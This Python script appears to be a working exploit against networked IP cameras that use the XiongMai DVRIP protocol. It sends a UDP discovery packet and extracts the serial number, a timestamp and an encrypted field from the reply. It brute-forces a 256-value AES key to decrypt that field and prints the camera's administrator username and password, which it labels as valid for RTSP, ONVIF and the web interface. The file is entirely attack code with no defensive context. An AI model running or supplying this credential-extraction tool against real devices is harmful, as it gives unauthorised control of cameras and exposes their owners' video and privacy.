#!/usr/bin/env python3
import base64, json, re, socket, struct, sys, os, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from xm_aes import aes128_cbc_decrypt
from cam_env import CAM_IP

PORT = 34569
IPSEARCH_REQ = 1530

def parse_json(body):
    depth = 0
    for i, c in enumerate(body):
        if c == 0x7B: depth += 1
        elif c == 0x7D: depth -= 1
        if depth == 0 and i > 0:
            return json.loads(body[:i + 1])
    raise ValueError('no json')

def ipsearch(target):
    body = b'{ "NetWork.IPSearch" : { } }'
    pkt = struct.pack('<BBBBIIHHI', 0xFF, 0, 0, 0, 0, 0, 0, IPSEARCH_REQ, len(body)) + body
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(2)
    s.bind(('0.0.0.0', PORT))
    for dest in (target, '255.255.255.255', target):
        s.sendto(pkt, (dest, PORT))
        t0 = time.time()
        while time.time() - t0 < 2:
            try:
                d, a = s.recvfrom(4096)
            except socket.timeout:
                break
            if a[0] != target:
                continue
            return parse_json(d[20:])['NetWork.NetCommon']
    raise SystemExit('[!] no IPSEARCH_RSP (cam offline? discovery disabled?)')

def crack(nc):
    sn = nc['SN']
    tm = re.search(r'(\d{2}:\d{2}:\d{2})', nc['OtherFunction']).group(1)
    ct = base64.b64decode(nc['RandomAcc'])
    for v in range(256):
        key = sn.encode()[1:7] + tm.encode() + b'%02x' % v
        pt = aes128_cbc_decrypt(key, ct)
        if pt.startswith(b'p1:'):
            m = re.match(rb'p1:(\S+) p2:(\S+)', pt.rstrip(b'\x00'))
            return key, m.group(1).decode(), m.group(2).decode()
    return None, None, None

def main():
    target = sys.argv[1] if len(sys.argv) > 1 else CAM_IP
    nc = ipsearch(target)
    print(f"SN={nc['SN']}")
    print(f"OF={nc['OtherFunction']}")
    print(f"RA={nc['RandomAcc']}")
    key, user, pwd = crack(nc)
    if key is None:
        raise SystemExit('[!] decrypt failed (format changed?)')
    print(f'key={key}')
    print(f'CREDS: {user}:{pwd}   <- full admin, valid for DVRIP/ONVIF/RTSP/web')

if __name__ == '__main__':
    main()
